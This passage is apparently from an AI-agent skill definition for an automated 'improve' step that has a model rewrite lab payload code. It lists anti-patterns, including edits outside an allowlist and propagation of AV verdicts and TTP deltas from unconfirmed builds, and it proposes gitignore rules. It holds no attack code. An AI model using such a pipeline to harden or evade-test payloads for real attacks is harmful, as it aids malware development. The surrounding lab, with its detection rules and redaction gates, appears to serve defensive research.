- ❌ **Skipping `--context` on chunked-mode calls.** The whole point of chunked mode is that the model still sees the full file — just doesn't have to re-emit it. Dropping `--context` collapses chunked mode into "blind rewrite of a disembodied snippet," which loses symbol awareness and produces worse code. Always pair `--region-only` with `--context`.
- ❌ **Parsing for `<thinking>` / `<|channel>` markers in the skill itself to decide whether a cycle succeeded.** Let `improve.py`'s sanitiser do that job — it exits 2 with no write when sanitised output falls below `--min-output-bytes`. The skill should only need to check exit code + destination file existence.
- ❌ **Asking the model to rewrite the preserved scaffold regions** (header comment, include block, typedefs, file-scope static data tables with hardcoded lab markers). These are decomposition-time "preserved verbatim" regions. They never reach the model.
- ❌ **Letting Phase 6 edit files outside the allowlist.** The six allowlisted targets (`lab/README.md`, `lab/ttp_analysis.md`, `metadata.json`, `lab/improvement_candidates.json`, `lab/payloads/scripts/build_and_stage.sh`, `lab/ttp_step_map.json`) are the full set. Editing Sigma / Suricata / Falco rules, verification / redaction audit files, or other payloads is out of scope and would invalidate downstream gates (`/verify`, `/redact`, `/push`).
- ❌ **Phase 6 blindly regex-substituting without anchors.** Every Phase 6 edit is anchored on a specific sentinel in the target file (fenced code block headers, table header rows, defined-macro names). If the anchor is missing — e.g. the operator has rewritten that section by hand — Phase 6 flags MANUAL and moves on. It never falls back to "just global regex the new value in place."
- ❌ **Phase 6 rewriting `manually_verified`, changing `tier`, or touching `has_lab` in `metadata.json`.** Those are editorial / review fields. Phase 6 only appends tags + preserves everything else.
- ❌ **Running Phase 6 on `IMPROVED + UNTESTED` / `CYCLES_EXHAUSTED` / `FAILED + ROLLED_BACK`.** Those verdicts mean the new payload hasn't been confirmed to work. Propagating sizes / AV-verdicts / TTP deltas from an unconfirmed build would lie to future readers. Skip with a recorded reason.

---

## GITIGNORE

The skill's outputs (`lab/improve.md`, `lab/improve_state.json`) and snapshot directory (`content/campaigns/.improve-backups/`) must be added to `content/campaigns/.gitignore` alongside the existing `verification.md` / `redaction.md` / `pipeline.md` rules. The `/push` skill's gitignore-integrity check will need its `REQUIRED` rule list updated to include these.

Suggested additions to `content/campaigns/.gitignore`:

```
.improve-backups/
*/lab/improve.md
*/lab/improve_state.json
```

Suggested additions to `/push`'s `REQUIRED` rule list (in `.claude/skills/push/SKILL.md`):

```
'\.improve-backups/'
'\*/lab/improve\.md'
'\*/lab/improve_state\.json'
```
